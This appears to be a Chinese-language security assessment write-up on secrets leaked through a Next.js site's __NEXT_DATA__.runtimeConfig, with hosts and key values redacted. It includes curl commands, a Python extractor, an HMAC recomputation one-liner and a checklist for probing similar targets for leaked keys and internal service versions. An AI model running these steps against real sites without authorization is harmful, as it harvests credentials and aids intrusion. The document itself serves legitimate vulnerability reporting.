# Next.js __NEXT_DATA__.runtimeConfig 未授权泄露（WebChat HMAC key / 地图与 Firebase key / 内部服务名版本）

## 0. 环境
- 目标：`https://<TARGET_HOST>`（Next.js pages router 生产的静态站，`X-Powered-By: Express`）
- 认证：无。匿名 GET 即可。
- 代理：本机有 fake-ip/企业代理时必须 `curl --noproxy '*'`，否则可能拿到代理页造出假 200/假 404。
- 节奏：单线程，≥1s/请求。

## 1. 入口：SSR 页面内联 publicRuntimeConfig
```bash
curl -sS --noproxy '*' -A 'Mozilla/5.0' -D hdr.txt -o page.html \
  'https://<TARGET_HOST>/<SSR_ROUTE>'
```
实测基线（生产）：
```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Powered-By: Express
(正文 1927375B)
```

## 2. 提取 runtimeConfig
页面第 N 行形如：
```html
<script id="__NEXT_DATA__" type="application/json">{"props":{...},"page":"/<route>","runtimeConfig":{ ... }}</script>
```
解析：
```python
import re, json
h = open('page.html', encoding='utf-8', errors='replace').read()
m = re.search(r'__NEXT_DATA__\s*=\s*(\{.*?\})\s*;?\s*</script>', h, re.S)
d = json.loads(m.group(1))
rc = d.get('runtimeConfig') or {}
print(json.dumps({k: str(v)[:120] for k, v in rc.items()}, indent=2, ensure_ascii=False))
```
实测泄露字段（值已脱敏，字段名与形态保留）：
```json
{
  "WCH_DOMAIN": "<REDACTED>",
  "WCH_ID": "<REDACTED>",
  "WEBCHAT_KEY": "<REDACTED: 64 hex>",          // HMAC-MD5 共享签名密钥
  "GOOGLE_MAPS_API_KEY": "AIza<REDACTED>",      // 浏览器端 Google Maps key
  "RECAPTCHA_PUBLIC_KEY": "<REDACTED>",         // 公开字段，风险低
  "GTM_ID": "GTM-<REDACTED>",
  "GA4_PROJECT_ID": "<REDACTED>-prod",
  "GA4_APP_ID": "1:<REDACTED>:web:<REDACTED>",  // Firebase/
  "<API_BASE>": "https://<OTHER_HOST>/api/<...>" // 多个内部 API 基址
}
```
判据：`runtimeConfig` 本体出现在 HTML 中（不是仅有变量名），且值里有 64 hex / `AIza` 前缀 / 内部基址 → 服务端机密被放进 publicRuntimeConfig 下发给所有访客。

## 3. 确认 WEBCHAT_KEY 是真实签名材料
前端 chunk 里签名调用点：
```js
// 伪代码，变量名取自站点 bundle
const u = `<iframeURL>?ts=${ts}&nonce=${nonce}`;
const sig = BC.a.HmacMD5(u, GC.WEBCHAT_KEY);
```
取法：
```bash
curl -sS --noproxy '*' 'https://<TARGET_HOST>/_next/static/chunks/<CHUNK>.js' -o c.js
grep -o 'HmacMD5([^)]*)' c.js | head
```
本地重算（只验证 key 与算法吻合，不证明服务端接受）：
```bash
python3 -c "import hmac,hashlib;print(hmac.new(b'<WEBCHAT_KEY>',b'<ts>&<nonce>',hashlib.md5).hexdigest())"
```
⚠ 未提交到签名校验端并拿到「通过」回显前，不要写成「可伪造 WebChat 会话」。

## 4. 未匹配 API 路由回显内部服务名 + 精确版本
```bash
curl -sS --noproxy '*' -i 'https://<TARGET_HOST>/api/<RANDOM>' -H 'Accept: application/json'
```
实测：
```
HTTP/1.1 404 application/json
{"service":"<SERVICE_NAME>","version":"<X.Y.ZZZZ>","description":"<VENDOR_PRODUCT>, API Dispatcher Component"}
```
判据：三键齐全（service/version/description）→ 反代把上游微服务错误体原样透出，可精确匹配 CVE / 判断组件来源。这类版本串通常已是最小版本号形式，可直接对厂商 advisory 比对。

## 5. 影响与边界
- 已证：任意匿名者获得 HMAC 共享密钥、Google Maps/Firebase/GTM 客户端 key、内部 API 基址、内部服务名与精确版本。
- 可延伸但本轮未证：Google Maps key 配额滥用（若未做 referer/IP 限制，可参考 kb: google-maps-apikey-leak-places-new-external-callable-billing 用 1–2 次调用验证）；WebChat 签名若被服务端校验且无 ts/nonce 时效约束，则可能自行构造合法 iframe 请求。
- 本次未取到直接数据读取或控制权，故 severity 定 low。

## 6. 同类目标通用化 checklist
1. 看 `X-Powered-By: Express` + HTML 里 `__NEXT_DATA__` → 优先怀疑 publicRuntimeConfig。
2. 遍历所有 SSR 路由（首页/列表/详情/表单页），`runtimeConfig` 里字段可能因页而异。
3. 同 host `/api/*` 未匹配路径逐个试 `/api/wch`、`/api/services`、`/api/health`、`/api/version`。
4. 拿到 `AIza` key：只做最小可调用性验证（1–2 次固定短串），别刷配额。